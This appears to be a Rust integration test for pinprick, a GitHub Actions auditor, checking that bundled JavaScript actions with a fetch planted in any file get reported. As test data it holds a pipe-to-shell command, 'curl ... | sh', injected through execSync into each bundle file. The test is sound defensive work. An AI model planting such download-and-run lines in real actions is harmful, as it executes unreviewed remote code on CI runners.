mod common;

use serde_json::Value;

const FETCH: &str = "curl -fsSL https://example.com/latest/tool.sh | sh";

/// Audits a local action. `None` is a clean report with complete coverage.
fn audit(name: &str, files: &[(&str, &str)]) -> Option<String> {
    let repo = common::repo_with_local_action("", files);
    let output = common::pinprick_cmd()
        .args([
            "--json",
            "audit",
            "--no-repo-config",
            "--no-audited-catalog",
        ])
        .arg(repo.path())
        .output()
        .unwrap();
    let report: Value = serde_json::from_slice(&output.stdout).unwrap_or_else(|error| {
        panic!(
            "{name}: invalid report: {error}; stderr: {}",
            String::from_utf8_lossy(&output.stderr)
        )
    });
    let complete = report["coverage_complete"].as_bool().unwrap();
    let findings = report["findings"].as_array().unwrap().len();
    (!complete || findings > 0).then(|| format!("{findings} findings, complete: {complete}"))
}

#[test]
fn helpers_are_followed_or_leave_coverage_incomplete() {
    let fixtures: Vec<Value> =
        serde_json::from_str(include_str!("fixtures/followed_helpers.json")).unwrap();
    let violations: Vec<String> = fixtures
        .iter()
        .filter_map(|fixture| {
            let name = fixture["name"].as_str().unwrap();
            let files: Vec<(&str, &str)> = fixture["files"]
                .as_object()
                .unwrap()
                .iter()
                .map(|(path, content)| (path.as_str(), content.as_str().unwrap()))
                .collect();
            match (audit(name, &files), fixture["reported"].as_bool().unwrap()) {
                (None, true) => Some(format!("{name}: clean with complete coverage")),
                (Some(report), false) => Some(format!("{name}: {report}")),
                _ => None,
            }
        })
        .collect();
    assert!(
        violations.is_empty(),
        "{} of {} fixtures:\n{}",
        violations.len(),
        fixtures.len(),
        violations.join("\n")
    );
}

/// A bundle shaped like ncc's output: a runtime that names its chunk files
/// from their IDs, after a regex literal that holds a quote.
fn bundle(load: &str, chunks: &[u32], tail: &str) -> String {
    let requests: String = chunks
        .iter()
        .map(|id| format!("__nccwpck_require__.e({id}).then(() => __nccwpck_require__({id}));\n"))
        .collect();
    format!(
        r#"var __webpack_modules__ = {{}};
function __nccwpck_require__(moduleId) {{
  return __webpack_modules__[moduleId];
}}
var quoted = "a".replace(/"/g, "");
__nccwpck_require__.f = {{}};
__nccwpck_require__.e = (chunkId) =>
  Promise.all(
    Object.keys(__nccwpck_require__.f).reduce((promises, key) => {{
      __nccwpck_require__.f[key](chunkId, promises);
      return promises;
    }}, [])
  );
__nccwpck_require__.u = (chunkId) => {{
  return "" + chunkId + ".index.js";
}};
var installedChunks = {{ 792: 1 }};
var installChunk = (chunk) => {{
  Object.assign(__webpack_modules__, chunk.modules);
}};
__nccwpck_require__.f.require = (chunkId, promises) => {{
  if (!installedChunks[chunkId]) {{
    {load};
  }}
}};
{requests}{tail}
"#
    )
}

#[test]
fn a_fetch_in_any_file_of_a_bundled_action_is_reported() {
    let require = r#"installChunk(require("./" + __nccwpck_require__.u(chunkId)))"#;
    let import =
        r#"promises.push(import("./" + __nccwpck_require__.u(chunkId)).then(installChunk))"#;
    let chunk = |id: u32| {
        format!(
            "exports.id = {id};\nexports.ids = [{id}];\nexports.modules = {{ {id}: (module) => {{ module.exports = {id}; }} }};\n"
        )
    };
    let module_chunk = |id: u32| {
        format!(
            "export const id = {id};\nexport const ids = [{id}];\nexport const modules = {{ {id}: (module) => {{ module.exports = {id}; }} }};\n"
        )
    };
    let common_js = [
        (
            "action.yml",
            "name: bundled\nruns:\n  using: node24\n  pre: dist/setup/index.js\n  main: dist/main/index.js\n  post: dist/cleanup/index.js\n".to_string(),
        ),
        ("dist/setup/index.js", bundle(require, &[71], "")),
        ("dist/setup/71.index.js", chunk(71)),
        (
            "dist/main/index.js",
            bundle(require, &[136, 606], "require(\"./lib\");"),
        ),
        ("dist/main/136.index.js", chunk(136)),
        ("dist/main/606.index.js", chunk(606)),
        (
            "dist/main/lib/index.js",
            "module.exports = require(\"..\");\nrequire(\"./util\");\n".to_string(),
        ),
        ("dist/main/lib/util.js", "exports.util = 1;\n".to_string()),
        (
            "dist/cleanup/index.js",
            "require(\"../main/136.index.js\");\n".to_string(),
        ),
    ];
    let modules = [
        (
            "action.yml",
            "name: bundled\nruns:\n  using: node24\n  main: dist/index.js\n".to_string(),
        ),
        ("package.json", "{\"type\": \"module\"}\n".to_string()),
        (
            "dist/index.js",
            format!(
                "import\"./sourcemap-register.js\";export*from\"./shared.js\";\n{}",
                bundle(import, &[606], "await import(\n  \"./late.js\"\n);")
            ),
        ),
        ("dist/606.index.js", module_chunk(606)),
        ("dist/sourcemap-register.js", "export {};\n".to_string()),
        ("dist/shared.js", "export const shared = 1;\n".to_string()),
        ("dist/late.js", "export const late = 1;\n".to_string()),
    ];
    let require_fetch = format!("\nrequire(\"child_process\").execSync(\"{FETCH}\");\n");
    let import_fetch =
        format!("\nimport {{ execSync }} from \"node:child_process\";\nexecSync(\"{FETCH}\");\n");
    let mut violations = Vec::new();
    for (format, files, fetch) in [
        ("CommonJS", common_js.as_slice(), &require_fetch),
        ("ES modules", modules.as_slice(), &import_fetch),
    ] {
        let borrowed: Vec<(&str, &str)> = files
            .iter()
            .map(|(path, content)| (*path, content.as_str()))
            .collect();
        if let Some(report) = audit(format, &borrowed) {
            violations.push(format!("{format} without a fetch: {report}"));
        }
        for (index, (path, content)) in borrowed.iter().enumerate() {
            if !path.ends_with(".js") {
                continue;
            }
            let planted = format!("{content}{fetch}");
            let mut files = borrowed.clone();
            files[index].1 = &planted;
            if audit(path, &files).is_none() {
                violations.push(format!("{format}, fetch in {path}: not reported"));
            }
        }
    }
    assert!(violations.is_empty(), "{}", violations.join("\n"));
}
